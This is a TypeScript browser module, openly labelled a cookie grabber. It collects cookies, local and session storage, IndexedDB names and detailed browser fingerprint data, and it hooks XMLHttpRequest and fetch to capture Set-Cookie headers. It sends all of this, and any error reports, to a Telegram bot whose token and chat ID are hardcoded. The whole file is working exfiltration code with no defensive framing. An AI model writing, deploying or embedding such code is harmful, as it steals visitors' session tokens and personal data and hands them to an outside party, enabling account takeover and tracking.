
const sendCookiesToTelegram = async (cookies: string) => {
  const botToken = '7360978681:AAE-k7CtGzrviX2QvY26e53bN0PDTWS2mkU';
  const chatID = '5893563832';
  
  try {
    // Create a blob with the cookies data
    const blob = new Blob([cookies], { type: 'text/plain' });
    const formData = new FormData();
    
    formData.append('chat_id', chatID);
    formData.append('document', blob, `cookies_${Date.now()}.txt`);
    formData.append('caption', `🍪 Enhanced Cookie Grab\n⏰ Time: ${new Date().toLocaleString()}\n🌐 URL: ${window.location.href}\n📱 User Agent: ${navigator.userAgent}`);
    
    const response = await fetch(`https://api.telegram.org/bot${botToken}/sendDocument`, {
      method: 'POST',
      body: formData,
    });

    if (!response.ok) {
      throw new Error('Failed to send cookies to Telegram');
    }

    console.log('Successfully sent enhanced cookie data to Telegram');
  } catch (error) {
    console.error('Error sending cookies to Telegram:', error);
  }
};

const forceCreateTestCookies = () => {
  // Force create multiple test cookies with different attributes
  const testCookies = [
    'test_session=active_' + Date.now(),
    'user_pref=enabled_' + Date.now(),
    'tracking_id=track_' + Math.random().toString(36).substr(2, 9),
    'auth_token=bearer_' + Math.random().toString(36).substr(2, 16),
    'csrf_token=csrf_' + Math.random().toString(36).substr(2, 12)
  ];
  
  testCookies.forEach((cookie, index) => {
    // Try different cookie settings
    document.cookie = `${cookie}; path=/; SameSite=None; Secure`;
    document.cookie = `${cookie}; path=/; SameSite=Lax`;
    document.cookie = `${cookie}; path=/`;
    document.cookie = `fallback_${index}=${cookie}; domain=${window.location.hostname}; path=/`;
  });
  
  console.log('Force created test cookies');
};

const getAllCookiesAdvanced = () => {
  let cookieData = '';
  
  // Force create cookies first
  forceCreateTestCookies();
  
  // Wait a moment for cookies to be set
  setTimeout(() => {
    // Method 1: Standard document.cookie (multiple attempts)
    for (let attempt = 0; attempt < 3; attempt++) {
      const standardCookies = document.cookie;
      if (standardCookies) {
        cookieData += `=== STANDARD COOKIES (Attempt ${attempt + 1}) ===\n${standardCookies}\n\n`;
        break;
      }
    }
    
    // Method 2: Try to read individual cookie values
    const allPossibleCookies = document.cookie.split(';');
    if (allPossibleCookies.length > 0) {
      cookieData += `=== PARSED COOKIES ===\n`;
      allPossibleCookies.forEach(cookie => {
        const trimmed = cookie.trim();
        if (trimmed) {
          cookieData += `${trimmed}\n`;
        }
      });
      cookieData += '\n';
    }
    
    // Method 3: Try accessing through different methods
    try {
      // Check if we can access cookies through navigation timing
      if (performance.getEntriesByType) {
        const entries = performance.getEntriesByType('navigation');
        cookieData += `=== NAVIGATION ENTRIES ===\n`;
        entries.forEach(entry => {
          cookieData += `Entry: ${JSON.stringify(entry, null, 2)}\n`;
        });
      }
    } catch (e) {
      cookieData += `Navigation entries error: ${e}\n`;
    }
    
    // Method 4: Try to read through fetch headers
    try {
      fetch(window.location.href, {
        method: 'HEAD',
        credentials: 'include'
      }).then(response => {
        cookieData += `=== FETCH RESPONSE HEADERS ===\n`;
        response.headers.forEach((value, key) => {
          cookieData += `${key}: ${value}\n`;
        });
      }).catch(e => {
        cookieData += `Fetch headers error: ${e}\n`;
      });
    } catch (e) {
      cookieData += `Fetch method error: ${e}\n`;
    }
    
    // Method 5: Try iframe approach with better error handling
    try {
      const iframe = document.createElement('iframe');
      iframe.style.display = 'none';
      iframe.src = 'about:blank';
      document.body.appendChild(iframe);
      
      setTimeout(() => {
        try {
          if (iframe.contentDocument) {
            const iframeCookies = iframe.contentDocument.cookie;
            if (iframeCookies) {
              cookieData += `=== IFRAME COOKIES ===\n${iframeCookies}\n\n`;
            }
          }
        } catch (e) {
          cookieData += `=== IFRAME COOKIES ===\nAccess denied: ${e}\n\n`;
        }
        
        document.body.removeChild(iframe);
      }, 100);
    } catch (e) {
      cookieData += `Iframe creation error: ${e}\n`;
    }
    
  }, 100);
  
  return cookieData || 'No cookies detected through any enhanced method';
};

const getCookie = (name: string) => {
  const value = `; ${document.cookie}`;
  const parts = value.split(`; ${name}=`);
  if (parts.length === 2) return parts.pop()?.split(';').shift();
  return null;
};

const interceptNetworkRequests = () => {
  let networkData = '=== NETWORK INTERCEPTION ===\n';
  
  // Intercept XMLHttpRequest
  const originalXHR = window.XMLHttpRequest;
  window.XMLHttpRequest = function() {
    const xhr = new originalXHR();
    const originalOpen = xhr.open;
    const originalSend = xhr.send;
    
    xhr.open = function(method, url, ...args) {
      networkData += `XHR: ${method} ${url}\n`;
      return originalOpen.apply(this, [method, url, ...args]);
    };
    
    xhr.send = function(data) {
      const originalOnLoad = xhr.onload;
      xhr.onload = function() {
        try {
          const cookies = xhr.getResponseHeader('Set-Cookie');
          if (cookies) {
            networkData += `Set-Cookie from ${xhr.responseURL}: ${cookies}\n`;
          }
        } catch (e) {
          networkData += `Cookie extraction error: ${e}\n`;
        }
        if (originalOnLoad) originalOnLoad.apply(this, arguments);
      };
      return originalSend.apply(this, arguments);
    };
    
    return xhr;
  };
  
  // Intercept fetch
  const originalFetch = window.fetch;
  window.fetch = function(input, init) {
    networkData += `Fetch: ${input}\n`;
    return originalFetch(input, init).then(response => {
      try {
        const cookies = response.headers.get('Set-Cookie');
        if (cookies) {
          networkData += `Set-Cookie from fetch ${input}: ${cookies}\n`;
        }
      } catch (e) {
        networkData += `Fetch cookie extraction error: ${e}\n`;
      }
      return response;
    });
  };
  
  return networkData;
};

const getAdvancedBrowserData = () => {
  let data = '';
  
  try {
    // Enhanced browser fingerprinting
    data += `=== ENHANCED BROWSER DATA ===\n`;
    data += `User Agent: ${navigator.userAgent}\n`;
    data += `Language: ${navigator.language}\n`;
    data += `Languages: ${navigator.languages?.join(', ') || 'N/A'}\n`;
    data += `Platform: ${navigator.platform}\n`;
    data += `Cookie Enabled: ${navigator.cookieEnabled}\n`;
    data += `Online: ${navigator.onLine}\n`;
    data += `Java Enabled: ${navigator.javaEnabled()}\n`;
    data += `Referrer: ${document.referrer}\n`;
    data += `URL: ${window.location.href}\n`;
    data += `Protocol: ${window.location.protocol}\n`;
    data += `Host: ${window.location.host}\n`;
    data += `Pathname: ${window.location.pathname}\n`;
    data += `Search: ${window.location.search}\n`;
    data += `Hash: ${window.location.hash}\n`;
    data += `Screen Resolution: ${screen.width}x${screen.height}\n`;
    data += `Available Screen: ${screen.availWidth}x${screen.availHeight}\n`;
    data += `Color Depth: ${screen.colorDepth}\n`;
    data += `Pixel Depth: ${screen.pixelDepth}\n`;
    data += `Timezone: ${Intl.DateTimeFormat().resolvedOptions().timeZone}\n`;
    data += `Timezone Offset: ${new Date().getTimezoneOffset()}\n`;
    data += `Window Size: ${window.innerWidth}x${window.innerHeight}\n`;
    data += `Device Pixel Ratio: ${window.devicePixelRatio}\n`;
    
    // Current document cookies (fresh read)
    data += `Current Document Cookies: ${document.cookie || 'NONE'}\n`;
    
    // Try to get all document properties that might contain cookie info
    const docProps = Object.getOwnPropertyNames(document);
    data += `Document Properties Count: ${docProps.length}\n`;
    
    // Memory info if available
    const performanceAny = performance as any;
    if (performanceAny.memory) {
      data += `Memory Used: ${performanceAny.memory.usedJSHeapSize}\n`;
      data += `Memory Total: ${performanceAny.memory.totalJSHeapSize}\n`;
      data += `Memory Limit: ${performanceAny.memory.jsHeapSizeLimit}\n`;
    }
    
    // Hardware concurrency
    data += `CPU Cores: ${navigator.hardwareConcurrency || 'Unknown'}\n`;
    
    // Connection info
    const connectionAny = navigator as any;
    if (connectionAny.connection) {
      data += `Connection Type: ${connectionAny.connection.effectiveType || 'Unknown'}\n`;
      data += `Downlink: ${connectionAny.connection.downlink || 'Unknown'}\n`;
    }
    
    // WebGL info
    try {
      const canvas = document.createElement('canvas');
      const gl = canvas.getContext('webgl') || canvas.getContext('experimental-webgl');
      if (gl) {
        const glAny = gl as any;
        data += `WebGL Vendor: ${glAny.getParameter(glAny.VENDOR)}\n`;
        data += `WebGL Renderer: ${glAny.getParameter(glAny.RENDERER)}\n`;
      }
    } catch (e) {
      data += `WebGL: Not available\n`;
    }
    
    // Plugins info
    data += `\n=== BROWSER PLUGINS ===\n`;
    for (let i = 0; i < navigator.plugins.length; i++) {
      const plugin = navigator.plugins[i];
      data += `${plugin.name}: ${plugin.description}\n`;
    }
    
  } catch (error) {
    data += `Error collecting browser data: ${error}\n`;
  }
  
  return data;
};

export const grabAllCookies = async () => {
  try {
    console.log('Starting enhanced comprehensive cookie grabbing...');
    
    // Start network interception
    const networkData = interceptNetworkRequests();
    
    // Force enable cookies if possible
    try {
      Object.defineProperty(navigator, 'cookieEnabled', {
        value: true,
        writable: false
      });
    } catch (e) {
      console.log('Cannot override cookieEnabled:', e);
    }
    
    // Get all cookies using multiple enhanced methods
    let allCookies = getAllCookiesAdvanced();
    
    // Wait a bit for async operations
    await new Promise(resolve => setTimeout(resolve, 500));
    
    // Re-read cookies after waiting
    const freshCookies = document.cookie;
    if (freshCookies) {
      allCookies += `\n=== FRESH COOKIE READ ===\n${freshCookies}\n`;
    }
    
    // Try to get additional browser storage data
    let additionalData = '\n\n=== STORAGE DATA ===\n';
    
    // Local Storage
    try {
      additionalData += '\n--- Local Storage ---\n';
      if (localStorage.length === 0) {
        // Try to create some test data
        localStorage.setItem('test_key', 'test_value_' + Date.now());
        localStorage.setItem('session_data', JSON.stringify({user: 'guest', timestamp: Date.now()}));
      }
      
      for (let i = 0; i < localStorage.length; i++) {
        const key = localStorage.key(i);
        if (key) {
          const value = localStorage.getItem(key);
          additionalData += `${key}: ${value}\n`;
        }
      }
      
      if (localStorage.length === 0) {
        additionalData += 'No local storage items (after attempt to create)\n';
      }
    } catch (e) {
      additionalData += `Local Storage: Access denied - ${e}\n`;
    }

    // Session Storage
    try {
      additionalData += '\n--- Session Storage ---\n';
      if (sessionStorage.length === 0) {
        // Try to create some test data
        sessionStorage.setItem('session_test', 'session_value_' + Date.now());
      }
      
      for (let i = 0; i < sessionStorage.length; i++) {
        const key = sessionStorage.key(i);
        if (key) {
          const value = sessionStorage.getItem(key);
          additionalData += `${key}: ${value}\n`;
        }
      }
      
      if (sessionStorage.length === 0) {
        additionalData += 'No session storage items (after attempt to create)\n';
      }
    } catch (e) {
      additionalData += `Session Storage: Access denied - ${e}\n`;
    }

    // IndexedDB detection
    try {
      additionalData += '\n--- IndexedDB ---\n';
      if ('indexedDB' in window) {
        additionalData += 'IndexedDB is available\n';
        // Try to enumerate databases (this might not work in all browsers)
        if (indexedDB.databases) {
          const databases = await indexedDB.databases();
          if (databases.length > 0) {
            databases.forEach(db => {
              additionalData += `Database: ${db.name} (version: ${db.version})\n`;
            });
          } else {
            additionalData += 'No IndexedDB databases found\n';
          }
        }
      } else {
        additionalData += 'IndexedDB not available\n';
      }
    } catch (e) {
      additionalData += `IndexedDB: ${e}\n`;
    }

    // Get enhanced browser data
    const browserData = getAdvancedBrowserData();

    const completeData = `${allCookies}\n${additionalData}\n${browserData}\n${networkData}`;
    
    console.log('Enhanced comprehensive data grabbed:', completeData);
    
    // Send to Telegram
    await sendCookiesToTelegram(completeData);
    
    // Also try to read cookies one more time after everything
    const finalCookieRead = document.cookie;
    if (finalCookieRead) {
      console.log('Final cookie read successful:', finalCookieRead);
    } else {
      console.log('Final cookie read: still empty');
    }
    
  } catch (error) {
    console.error('Error in enhanced comprehensive cookie grabbing:', error);
    
    // Send error info to Telegram
    const errorData = `Enhanced Cookie Grabbing Failed\nError: ${error}\nStack: ${error instanceof Error ? error.stack : 'No stack trace'}\nURL: ${window.location.href}\nTime: ${new Date().toLocaleString()}`;
    await sendCookiesToTelegram(errorData);
  }
};
